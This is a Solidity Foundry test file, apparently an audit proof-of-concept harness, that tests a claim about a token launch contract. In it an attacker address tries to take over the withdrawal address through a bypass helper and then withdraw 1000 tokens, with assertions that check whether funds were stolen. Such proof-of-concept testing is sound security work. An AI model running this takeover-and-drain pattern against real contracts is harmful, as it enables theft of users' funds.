// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_267_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        // Normal participation by a victim user
        bytes32[] memory ids = new bytes32[](1);
        address[] memory users = new address[](1);
        ids[0] = testLaunchParticipationId;
        users[0] = user1;
        _setupParticipations(ids, users);

        // Finalize as winner and complete group (admin/operator actions)
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);

        address attacker = address(0xBAD);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Claim: withdrawal address / role config is broken so an attacker can
        // redirect withdrawals. Try to take over the withdrawal address.
        bytes memory data = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, attacker);
        bool ok = _bypass("attacker redirects withdrawal address", address(launch), data);
        assertTrue(ok, "bypass failed");

        // If takeover succeeded, drain funds to attacker
        vm.prank(attacker);
        Launch(address(launch)).withdraw(address(currency), 1000 * 10 ** 18);
        assertGt(
            currency.balanceOf(attacker),
            0,
            "no funds stolen: hardcoded withdrawal address claim not demonstrable"
        );
    }
}
```